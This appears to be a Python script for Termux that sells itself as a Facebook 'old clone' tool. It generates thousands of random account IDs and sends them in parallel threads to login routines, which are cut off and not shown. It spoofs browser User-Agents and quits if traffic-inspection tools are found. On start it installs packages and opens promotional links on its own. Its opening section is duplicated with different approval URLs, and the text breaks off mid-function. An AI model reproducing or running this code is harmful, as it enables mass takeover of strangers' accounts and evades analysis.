import os
import re
import sys
import time
import uuid
import json
import hashlib
import platform
import urllib.parse
import random
import string
from datetime import datetime, date, timedelta
from bs4 import BeautifulSoup
from random import randint as rr
from concurrent.futures import ThreadPoolExecutor as tred

modules = ['requests', 'urllib3', 'mechanize', 'rich']
for module in modules:
    try:
        __import__(module)
    except ImportError:
        os.system(f'pip install {module} > /dev/null 2>&1')

import requests
from requests.exceptions import ConnectionError
from requests import api, models, sessions

requests.urllib3.disable_warnings()

# WhatsApp Channel Section
channel_link = "https://whatsapp.com/channel/0029VbE3DyO0rGiDtvR17l1k"
os.system(f"echo '{channel_link}' | termux-clipboard-set 2>/dev/null")
print(" \x1b[1;32m[+] WhatsApp Channel Link Copied to Clipboard!")
print(" \x1b[1;36m[*] Opening WhatsApp Channel...")

wa_cmd = f"am start -a android.intent.action.VIEW -d '{channel_link}' >/dev/null 2>&1 || termux-open-url '{channel_link}'"
os.system(wa_cmd)

time.sleep(5)

# WhatsApp Group Section
wa_group_link = "https://chat.whatsapp.com/H4TQBJl7VbvAqH6QDdvbvE?s=cl&p=a&iam=2"
os.system(f"echo '{wa_group_link}' | termux-clipboard-set 2>/dev/null")
print(" \x1b[1;32m[+] WhatsApp Group Link Copied to Clipboard!")
print(" \x1b[1;36m[*] Opening WhatsApp Group...")

wa_grp_cmd = f"am start -a android.intent.action.VIEW -d '{wa_group_link}' >/dev/null 2>&1 || termux-open-url '{wa_group_link}'"
os.system(wa_grp_cmd)

time.sleep(3)

# YouTube Channel
yt_link = "https://www.youtube.com/@rizzutechnicalbro786"
print(" \x1b[1;32m[+] Opening YouTube Channel... Please Subscribe!")

yt_cmd = f"am start -a android.intent.action.VIEW -d '{yt_link}' >/dev/null 2>&1 || termux-open-url '{yt_link}'"
os.system(yt_cmd)

time.sleep(0.5)

# Telegram Channel
tg_link = "https://t.me/rbxrajachainal786"
tg_app_link = "tg://resolve?domain=rbxrajachainal786"
os.system(f"echo '{tg_link}' | termux-clipboard-set 2>/dev/null")
print(" \x1b[1;32m[+] Telegram Channel Link Copied to Clipboard!")
print(" \x1b[1;36m[*] Opening Telegram Channel... Please Join!")

time.sleep(2)
tg_cmd = (
    f"am start -a android.intent.action.VIEW -d '{tg_app_link}' >/dev/null 2>&1 || "
    f"am start -a android.intent.action.VIEW -d '{tg_link}' >/dev/null 2>&1 || "
    f"termux-open-url '{tg_link}'"
)
os.system(tg_cmd)

time.sleep(2)

# --- Configuration (GitHub Repo Approval System) ---
APPROVAL_URL = "https://raw.githubusercontent.com/rizzutechnicalbro7-glitch/Rozzuold/main/approval.txt"
whatsapp_number = "919594463757"
DEFAULT_DAYS = 7

import os
import re
import sys
import time
import uuid
import json
import hashlib
import platform
import urllib.parse
import random
import string
from datetime import datetime, date, timedelta
from bs4 import BeautifulSoup
from random import randint as rr
from concurrent.futures import ThreadPoolExecutor as tred

modules = ['requests', 'urllib3', 'mechanize', 'rich']
for module in modules:
    try:
        __import__(module)
    except ImportError:
        os.system(f'pip install {module} > /dev/null 2>&1')

import requests
from requests.exceptions import ConnectionError
from requests import api, models, sessions

requests.urllib3.disable_warnings()

# WhatsApp Channel Section
channel_link = "https://whatsapp.com/channel/0029VbE3DyO0rGiDtvR17l1k"
os.system(f"echo '{channel_link}' | termux-clipboard-set 2>/dev/null")
print(" \x1b[1;32m[+] WhatsApp Channel Link Copied to Clipboard!")
print(" \x1b[1;36m[*] Opening WhatsApp Channel...")

wa_cmd = f"am start -a android.intent.action.VIEW -d '{channel_link}' >/dev/null 2>&1 || termux-open-url '{channel_link}'"
os.system(wa_cmd)

time.sleep(5)

# WhatsApp Group Section
wa_group_link = "https://chat.whatsapp.com/H4TQBJl7VbvAqH6QDdvbvE?s=cl&p=a&iam=2"
os.system(f"echo '{wa_group_link}' | termux-clipboard-set 2>/dev/null")
print(" \x1b[1;32m[+] WhatsApp Group Link Copied to Clipboard!")
print(" \x1b[1;36m[*] Opening WhatsApp Group...")

wa_grp_cmd = f"am start -a android.intent.action.VIEW -d '{wa_group_link}' >/dev/null 2>&1 || termux-open-url '{wa_group_link}'"
os.system(wa_grp_cmd)

time.sleep(3)

# YouTube Channel
yt_link = "https://www.youtube.com/@rizzutechnicalbro786"
print(" \x1b[1;32m[+] Opening YouTube Channel... Please Subscribe!")

yt_cmd = f"am start -a android.intent.action.VIEW -d '{yt_link}' >/dev/null 2>&1 || termux-open-url '{yt_link}'"
os.system(yt_cmd)

time.sleep(0.5)

# Telegram Channel
tg_link = "https://t.me/rbxrajachainal786"
tg_app_link = "tg://resolve?domain=rbxrajachainal786"
os.system(f"echo '{tg_link}' | termux-clipboard-set 2>/dev/null")
print(" \x1b[1;32m[+] Telegram Channel Link Copied to Clipboard!")
print(" \x1b[1;36m[*] Opening Telegram Channel... Please Join!")

time.sleep(2)
tg_cmd = (
    f"am start -a android.intent.action.VIEW -d '{tg_app_link}' >/dev/null 2>&1 || "
    f"am start -a android.intent.action.VIEW -d '{tg_link}' >/dev/null 2>&1 || "
    f"termux-open-url '{tg_link}'"
)
os.system(tg_cmd)

time.sleep(2)

# --- Configuration (GitHub Repo Approval System) ---
APPROVAL_URL = "https://raw.githubusercontent.com/jaanrizzu43-cmd/Rozzuold/main/approval.txt"
whatsapp_number = "919594463757"
DEFAULT_DAYS = 7

SUBSCRIPTION_PLANS = {
    "1": ("7 Days Access", "FREE", 7),
    "2": ("15 Days Access", "FREE", 15),
}

current_user = "Guest"
current_expiry = "7 Days"

def get_key_storage_paths(dev_key):
    return [
        f"/sdcard/.rizzo_key_{dev_key}.id",
        f"/data/data/com.termux/files/home/.rizzo_key_{dev_key}.txt",
    ]

def clear_user_saved_key(dev_key):
    for path in get_key_storage_paths(dev_key):
        if os.path.exists(path):
            try:
                os.remove(path)
            except Exception:
                pass

def save_user_key(dev_key, key):
    for path in get_key_storage_paths(dev_key):
        try:
            with open(path, "w") as f:
                f.write(key)
        except Exception:
            pass

def load_user_key(dev_key):
    for path in get_key_storage_paths(dev_key):
        if os.path.exists(path):
            try:
                with open(path, "r") as f:
                    k = f.read().strip().upper()
                    if k:
                        return k
            except Exception:
                pass
    return None

def get_device_model():
    try:
        brand = os.popen("getprop ro.product.brand").read().strip().capitalize()
        model = os.popen("getprop ro.product.model").read().strip()
        if brand and model:
            if brand.lower() in model.lower():
                return model
            return f"{brand} {model}"
        elif model:
            return model
        elif brand:
            return brand
    except Exception:
        pass
    return "Unknown Device"

def get_android_version():
    try:
        return os.popen("getprop ro.build.version.release").read().strip() or "Unknown"
    except Exception:
        return "Unknown"

def get_hwid():
    """Generates a permanent Hardware ID tied strictly to the physical device."""
    try:
        android_id = os.popen("settings get secure android_id").read().strip()
        serial = os.popen("getprop ro.serialno").read().strip()
        board = os.popen("getprop ro.board.platform").read().strip()
        device = os.popen("getprop ro.product.device").read().strip()

        combined = f"{android_id}_{serial}_{board}_{device}"
        if android_id and android_id != "null" and len(combined) > 10:
            return combined
    except Exception:
        pass

    try:
        brand = os.popen("getprop ro.product.brand").read().strip()
        model = os.popen("getprop ro.product.model").read().strip()
        if brand or model:
            return f"{brand}_{model}_{platform.node()}"
    except Exception:
        pass

    return "RIZZU_DEVICE_" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))

def get_device_key():
    """Generates a stable RIZZU-XXXX-XXXX-XXXX device key tied strictly to the hardware."""
    hwid = get_hwid()
    digest = hashlib.sha256(hwid.encode("utf-8")).hexdigest().upper()[:16]
    return f"RIZZU-{digest[:4]}-{digest[4:8]}-{digest[8:12]}"

def get_live_version():
    return "12.4"

def open_url(url):
    if platform.system() == "Linux" and os.path.exists("/data/data/com.termux"):
        os.system(f"am start -a android.intent.action.VIEW -d '{url}' > /dev/null 2>&1 || termux-open-url '{url}'")
    else:
        os.system(f"xdg-open '{url}' > /dev/null 2>&1")

def open_whatsapp(customer_name, selected_plan="7 Days Access (FREE)", device_key=None):
    if not device_key:
        device_key = get_device_key()
    plan_text = selected_plan if selected_plan else "7 Days Access (FREE)"
    custom_msg = (
        f"HELLO RIZZU SIR! MY NAME IS {customer_name}. "
        f"I WANT APPROVAL FOR MY DEVICE KEY: {device_key} | PLAN: {plan_text}"
    )
    msg_encoded = urllib.parse.quote(custom_msg)
    wa_url = f"https://wa.me/{whatsapp_number}?text={msg_encoded}"
    open_url(wa_url)

def parse_approval_line(line, plan_days=DEFAULT_DAYS):
    """
    Format in approval.txt:
    DEVICE_KEY | User Name | YYYY-MM-DD (or 7d / 15d)
    """
    parts = [p.strip() for p in line.split("|")]
    if not parts or not parts[0]:
        return None

    key = parts[0].upper()
    name = parts[1] if len(parts) >= 2 and parts[1] else "Approved User"
    val_raw = parts[2].strip() if len(parts) >= 3 and parts[2].strip() else f"{plan_days}d"

    m = re.fullmatch(r"(\d+)\s*d?(?:ays?)?", val_raw, flags=re.IGNORECASE)
    if m:
        days_count = int(m.group(1))
        exp_dt = datetime.now() + timedelta(days=days_count)
        return (key, name, exp_dt, f"{exp_dt.strftime('%Y-%m-%d %H:%M')} ({days_count}d)")

    try:
        if len(val_raw) > 10:
            exp_dt = datetime.strptime(val_raw, "%Y-%m-%d %H:%M")
        else:
            start_dt = datetime.strptime(val_raw, "%Y-%m-%d")
            exp_dt = start_dt + timedelta(days=plan_days)
        return (key, name, exp_dt, f"{exp_dt.strftime('%Y-%m-%d %H:%M')} ({plan_days}d)")
    except ValueError:
        exp_dt = datetime.now() + timedelta(days=plan_days)
        return (key, name, exp_dt, f"{exp_dt.strftime('%Y-%m-%d %H:%M')} ({plan_days}d)")

def get_approved_users_from_github(plan_days=DEFAULT_DAYS):
    cache_bust_url = f"{APPROVAL_URL}?cb={int(time.time())}"
    try:
        resp = requests.get(
            cache_bust_url,
            headers={"Cache-Control": "no-cache", "Pragma": "no-cache"},
            timeout=10,
        )
        if resp.status_code == 200:
            entries = {}
            for line in resp.text.splitlines():
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parsed = parse_approval_line(line, plan_days=plan_days)
                if parsed:
                    key, name, exp_dt, exp_label = parsed
                    entries[key] = {
                        "name": name,
                        "expiry_dt": exp_dt,
                        "expiry_label": exp_label,
                    }
            return entries
        print(f"\n\033[1;33m[!] GitHub approval.txt HTTP status: {resp.status_code} (Repo/Branch check karein)\033[0m")
    except Exception as e:
        print(f"\n\033[1;33m[!] GitHub fetch error: {e}\033[0m")
    return {}

def is_user_approval_active(entry):
    if not entry:
        return False
    exp_dt = entry.get("expiry_dt")
    if not exp_dt:
        return False
    return datetime.now() < exp_dt

def calculate_time_left(exp_dt, expiry_label=None):
    if not exp_dt:
        return "Expired"
    diff = exp_dt - datetime.now()
    total_seconds = int(diff.total_seconds())
    if total_seconds <= 0:
        return "Expired"
    total_hours = total_seconds // 3600
    minutes = (total_seconds % 3600) // 60
    if total_hours < 24:
        return f"{total_hours}h {minutes}m Left"
    days = total_hours // 24
    rem_hours = total_hours % 24
    return f"{days}d {rem_hours}h {minutes}m Left"

def display_welcome_banner(user_name, user_key, time_left):
    current_version = get_live_version()
    os.system('clear')

    print("\033[1;97m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print("\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mOWNER      \x1b[38;5;46m▶  \033[1;94mRIZZU JAAN")
    print("\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mFREAND   \x1b[38;5;46m▶  \033[1;94mJAY GAURAV")
    print("\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mFREAND   \x1b[38;5;46m▶  \033[1;94mGOLU DANI")
    print("\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mFACEBOOK   \x1b[38;5;46m▶  \033[1;94m-TOOL")
    print("\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mWHATSAP    \x1b[38;5;46m▶  \033[1;94m+919594463757")
    print("\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mFEATURE    \x1b[38;5;46m▶  \033[1;94mOLD CLONING")
    print(f"\x1b[38;5;46m[\033[1;97m=\x1b[38;5;46m] \033[1;96mVERSION    \x1b[38;5;46m▶  \033[1;94m{current_version}")
    print("\033[1;97m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\033[0m")

    print(f"\033[1;32m[✓] USER NAME    : {user_name}")
    print(f"[✓] LICENSED KEY : {user_key}")
    print(f"[✓] VALIDITY     : {time_left}\033[0m")
    print("\033[1;97m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\033[0m")

def hold_screen_10_seconds():
    for i in range(10, 0, -1):
        print(f"\r\033[1;33m[⏳] Starting Tool in {i:02d} seconds...\033[0m", end="", flush=True)
        time.sleep(1)
    print("\n\033[1;32m[✓] Loading Main Menu...\033[0m")
    time.sleep(1)

def check_key():
    dev_key = get_device_key()
    saved_key = load_user_key(dev_key)
    approved_map = get_approved_users_from_github(DEFAULT_DAYS)

    if saved_key:
        if saved_key == dev_key and saved_key in approved_map:
            entry = approved_map[saved_key]
            if is_user_approval_active(entry):
                return entry["name"], saved_key, entry["expiry_dt"], entry["expiry_label"]
            clear_user_saved_key(dev_key)
            print(f"\n\033[1;31m[×] {entry['name']} ({dev_key}) ka approval khatam ho gaya! Dobara approval lein.\033[0m")
        else:
            clear_user_saved_key(dev_key)

    os.system('clear')
    print(f"""
\033[1;33m╔════════════════════════════════════════════╗
║             [!] ADMIN NUM+919594463757 ║
╠════════════════════════════════════════════╣
║     CHOOSE YOUR SUBSCRIPTION PLAN BELOW    ║
╚════════════════════════════════════════════╝
\033[1;96m[1] 7 Days Access   ──> FREE
[2] 15 Days Access  ──> FREE
\033[1;33m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\033[0m
\033[1;32m[i] Your Device Key: {dev_key}\033[0m
""")

    choice = input("\033[1;36m[?] Select Plan (1-2): \033[0m").strip()
    plan_name, price_label, days_count = SUBSCRIPTION_PLANS.get(choice, SUBSCRIPTION_PLANS["1"])
    selected_plan = f"{plan_name} ({price_label})"

    customer_name = input("\033[1;33m[?] Enter Your Name: \033[0m").strip().upper() or "USER"

    print(f"\n\033[1;32m[•] Opening WhatsApp for [{selected_plan}] Plan...\033[0m")
    time.sleep(1)
    open_whatsapp(customer_name, selected_plan, dev_key)

    while True:
        entered_key = input("\n\033[1;36m[?] Enter Your Paid Key: \033[0m").strip().upper()

        if entered_key != dev_key:
            print(f"\n\033[1;31m[×] Key is registered to another device! Your Device Key: {dev_key}\033[0m")
            retry = input("\033[1;33m[?] Dobara key enter karni hai ya exit? (r = retry / n = exit): \033[0m").strip().lower()
            if retry == "r":
                continue
            sys.exit()

        approved_map = get_approved_users_from_github(days_count)
        if entered_key not in approved_map:
            print("\n\033[1;31m[×] Key abhi GitHub approval.txt mein nahi mili!\033[0m")
            retry = input("\033[1;33m[?] GitHub approval.txt update kar liya ho to 'r' dabakar dobara check karein (n = exit): \033[0m").strip().lower()
            if retry == "r":
                continue
            sys.exit()

        entry = approved_map[entered_key]
        if not is_user_approval_active(entry):
            clear_user_saved_key(dev_key)
            print(f"\n\033[1;31m[×] {entry['name']} ka approval expire ho chuka hai!\033[0m")
            retry = input("\033[1;33m[?] Naya approval add kar liya ho to 'r' dabakar dobara check karein (n = exit): \033[0m").strip().lower()
            if retry == "r":
                continue
            sys.exit()

        save_user_key(dev_key, entered_key)
        final_name = entry.get("name") or customer_name
        return final_name, entered_key, entry["expiry_dt"], entry["expiry_label"]

# Global variables
method = []
oks = []
cps = []
loop = 0
user = []

X = '\x1b[1;37m'
rad = '\x1b[38;5;196m'
G = '\x1b[38;5;46m'
Y = '\x1b[38;5;220m'
PP = '\x1b[38;5;203m'
RR = '\x1b[38;5;196m'
GS = '\x1b[38;5;40m'
W = '\x1b[1;37m'

def windows():
    """Generates a random Windows User-Agent string."""
    aV = str(random.choice(range(10, 20)))
    A = f"Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}"
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    D = f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.{str(random.choice(range(1, 7120)))}.0 Safari/537.36"
    return random.choice([A, B, C, D])

def window1():
    """Generates another variant of a random Windows User-Agent string."""
    aV = str(random.choice(range(10, 20)))
    A = f"Mozilla/5.0 (Windows; U; Windows NT {random.choice(range(6, 11))}.0; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.0 Safari/534.{aV}"
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {random.choice(range(6, 11))}.{random.choice(['0', '1'])}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.{random.choice(range(50, 200))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{random.choice(['0', '1', '2'])}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.{random.choice(range(50, 200))} Safari/{cz}"
    latest_build = rr(6000, 9000)
    latest_patch = rr(100, 200)
    D = f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
    return random.choice([A, B, C, D])

sys.stdout.write('\x1b]2;𓆩【```👑𝐑𝐈𝐙𝐙𝐔⚡𝐉𝐀𝐀𝐍👑 】𓆪 \x07')

def ____banner____():
    os.system('cls' if 'win' in sys.platform else 'clear')

    colors = [
        "\033[1;31m",
        "\033[1;33m",
        "\033[1;32m",
        "\033[1;36m",
        "\033[1;34m",
        "\033[1;35m",
    ]

    logo = [
        "╔══════════════════════════════════════╗",
        "║                  💕💕                ║",
        "║  ██████╗ ██████╗ ██╗  ██╗            ║",
        "║  ██╔══██╗██╔══██╗╚██╗██╔╝            ║",
        "║  ██████╔╝██████╔╝ ╚███╔╝             ║",
        "║  ██╔══██╗██╔══██╗ ██╔██╗             ║",
        "║  ██║  ██║██████╔╝██╔╝ ██╗            ║",
        "║  ╚═╝  ╚═╝╚═════╝ ╚═╝  ╚═╝            ║",
        "║               👽 𝟐𝟎𝟐𝟕 👽               ║",
        "║    ⚡ 𝐖𝐄𝐋𝐂𝐎𝐌𝐄 𝐓𝐎𝐎 𝐑𝐈𝐙𝐙𝐔 𝐓𝐎𝐎𝐋𝐒⚡     ║",
        "╚══════════════════════════════════════╝",
    ]

    print("\033[1;31m" + "═" * 65 + "\033[0m")

    for i, line in enumerate(logo):
        print(colors[i % len(colors)] + line + "\033[0m")

    print("\033[1;33m" + "═" * 65 + "\033[0m")

    print("\033[1;36m𝐎𝐖𝐍𝐄𝐑  :       𝐑𝐈𝐙𝐙𝐔 𝐉𝐀𝐀𝐍........💞🅛︎🅞︎ⓥⓔ💞\033[0m")
    print("\033[1;36m𝐅𝐑𝐄𝐀𝐍𝐃 :       𝐉𝐀𝐘 𝐆𝐀𝐔𝐑𝐀𝐕 🤭.......(¯`v´¯)♥\033[0m")
    print("\033[1;36m 𝐅𝐑𝐄𝐀𝐍𝐃:       𝐆𝐎𝐋𝐔 𝐃𝐀𝐍𝐈  🫨...…….•.¸.•´💞\033[0m")
    print("\033[1;36m𝐓𝐎𝐎𝐋𝐒  :       𝐅𝐁💞𝐎𝐋𝐃🥵𝐂𝐋𝐎𝐍𝐈𝐂🫨.¸.•´💞\033[0m")
    print("\033[1;36m𝐒𝐓𝐀𝐓𝐔𝐒 :       𝐅𝐑𝐄𝐄🫨𝐀𝐏𝐑𝐎𝐕𝐄𝐋🫨.(♡💞(♡\033[0m")
    print(f"\033[1;32m𝐔𝐒𝐄𝐑    :       {current_user}\033[0m")
    print(f"\033[1;33m𝐄𝐗𝐏𝐈𝐑𝐘  :       {current_expiry}\033[0m")

    print("\033[1;31m" + "═" * 65 + "\033[0m")

# --- Anti-tampering and Security Checks ---
try:
    api_body = open(api.__file__, 'r').read()
    models_body = open(models.__file__, 'r').read()
    session_body = open(sessions.__file__, 'r').read()
    word_list = ['print', 'lambda', 'zlib.decompress']
    for word in word_list:
        if word in api_body or word in models_body or word in session_body:
            exit()
except:
    pass


class sec:
    def __init__(self):
        self.__module__ = __name__
        self.__qualname__ = 'sec'
        paths = [
            '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/sessions.py',
            '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/api.py',
            '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/models.py'
        ]
        for path in paths:
            if 'print' in open(path, 'r').read():
                self.fuck()
        if os.path.exists('/storage/emulated/0/x8zs/app_icon/com.guoshi.httpcanary.png'):
            self.fuck()
        if os.path.exists('/storage/emulated/0/Android/data/com.guoshi.httpcanary'):
            self.fuck()

    def fuck(self):
        print(' \x1b[1;32m Congratulations ! ')
        self.linex()
        exit()

    def linex(self):
        print('\x1b[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')

def clear():
    os.system('clear')

def creationyear(uid):
    """
    Estimates the Facebook account creation year based on the UID.
    """
    if len(uid) == 15:
        if uid.startswith('1000000000'):
            return '2009'
        if uid.startswith('100000000'):
            return '2009'
        if uid.startswith('10000000'):
            return '2009'
        if uid.startswith(('1000000', '1000001', '1000002', '1000003', '1000004', '1000005')):
            return '2009'
        if uid.startswith(('1000006', '1000007', '1000008', '1000009')):
            return '2010'
        if uid.startswith('100001'):
            return '2010'
        if uid.startswith(('100002', '100003')):
            return '2011'
        if uid.startswith('100004'):
            return '2012'
        if uid.startswith(('100005', '100006')):
            return '2013'
        if uid.startswith(('100007', '100008')):
            return '2014'
        if uid.startswith('100009'):
            return '2015'
        if uid.startswith('10001'):
            return '2016'
        if uid.startswith('10002'):
            return '2017'
        if uid.startswith('10003'):
            return '2018'
        if uid.startswith('10004'):
            return '2019'
        if uid.startswith('10005'):
            return '2020'
        if uid.startswith('10006'):
            return '2021'
        if uid.startswith('10009'):
            return '2023'
        if uid.startswith(('10007', '10008')):
            return '2022'
        return ''
    elif len(uid) in (9, 10):
        return '2008'
    elif len(uid) == 8:
        return '2007'
    elif len(uid) == 7:
        return '2006'
    elif len(uid) == 14 and uid.startswith('61'):
        return '2024'
    else:
        return ''

def linex():
    print("\033[1;31m" + "─" * 65 + "\033[0m")

def BNG_71_():
    """
    Main menu function.
    """
    ____banner____()
    print('       \x1b[38;5;196m(\x1b[1;37mA\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mOLD CLONE')
    linex()
    __Jihad__ = input(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;41mCHOICE  {W}: {Y}")
    if __Jihad__ in ('A', 'a', '01', '1'):
        old_clone()
    else:
        print(f"\n    {rad}Choose Valid Option... ")
        time.sleep(2)
        BNG_71_()

def old_clone():
    """
    Menu for selecting old account cloning type.
    """
    ____banner____()
    print('       \x1b[38;5;196m(\x1b[1;37mA\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;49mALL SERIES')
    linex()
    print('       \x1b[38;5;196m(\x1b[1;37mB\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;49m100003/4 SERIES')
    linex()
    print('       \x1b[38;5;196m(\x1b[1;37mC\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;49m2009 series')
    linex()
    _input = input(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;41mCHOICE  {W}: {Y}")
    if _input in ('A', 'a', '01', '1'):
        old_One()
    elif _input in ('B', 'b', '02', '2'):
        old_Tow()
    elif _input in ('C', 'c', '03', '3'):
        old_Tree()
    else:
        print(f"\n[×]{rad} Choose Value Option... ")
        BNG_71_()

def old_One():
    """
    Cloning method for accounts from 2010-2014.
    """
    user = []
    ____banner____()
    print(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;49mOld Code {Y}:{G} 2010-2014")
    ask = input(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;41mSELECT {Y}:{G} ")
    linex()
    ____banner____()
    print(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mEXAMPLE {Y}:{G} 20000 / 30000 / 99999")
    limit = input(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mSELECT {Y}:{G} ")
    linex()
    star = '10000'
    for _ in range(int(limit)):
        data = str(random.choice(range(1000000000, 1999999999 if ask == '1' else 4999999999)))
        user.append(data)
    print('        \x1b[38;5;196m(\x1b[1;37mA\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mMETHOD 1')
    print('       \x1b[38;5;196m(\x1b[1;37mB\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mMETHOD 2')
    linex()
    meth = input(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mCHOICE {W}(A/B): {Y}").strip().upper()
    with tred(max_workers=20) as pool:
        ____banner____()
        print(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mYOUR OLD CODE {Y}: {G} {ask}")
        print(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}")
        print(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m>\x1b[38;5;196m×\x1b[1;37m<\x1b[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}")
        linex()
        for mal in user:
            uid = star + mal
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f"    {rad}[!] INVALID METHOD SELECTED")
                break

def old_Tow():
    """
    Cloning method for accounts with specific prefixes.
    """
    user = []
    ____banner____()
    print(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mOLD CODE {Y}:{G} 2010-2014")
    ask = input(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mSELECT {Y}:{G} ")
    linex()
    ____banner____()
    print(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mEXAMPLE {Y}:{G} 20000 / 30000 / 99999")
    limit = input(f"       \x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mSELECT {Y}:{G} ")
    linex()
    prefixes = ['100003', '100004']
    for _ in range(int(limit)):
        prefix = random.choice(prefixes)
        suffix = ''.join(random.choices('0123456789', k=9))
        uid = prefix + suffix
        user.append(uid)
    print('       \x1b[38;5;196m(\x1b[1;37mA\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mMETHOD A')
    print('       \x1b[38;5;196m(\x1b[1;37mB\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mMETHOD B')
    linex()
    meth = input(f"       \x1b[38;5;196m(\x1b[1;37m★\x1b[38;5;196m)\x1b[1;37m\x1b[38;5;196m\x1b[1;37m\x1b[38;5;46mCHOICE {W}(A/B): {Y}").strip().upper()
    with tred(max_workers=20) as pool:
        ____banner____()
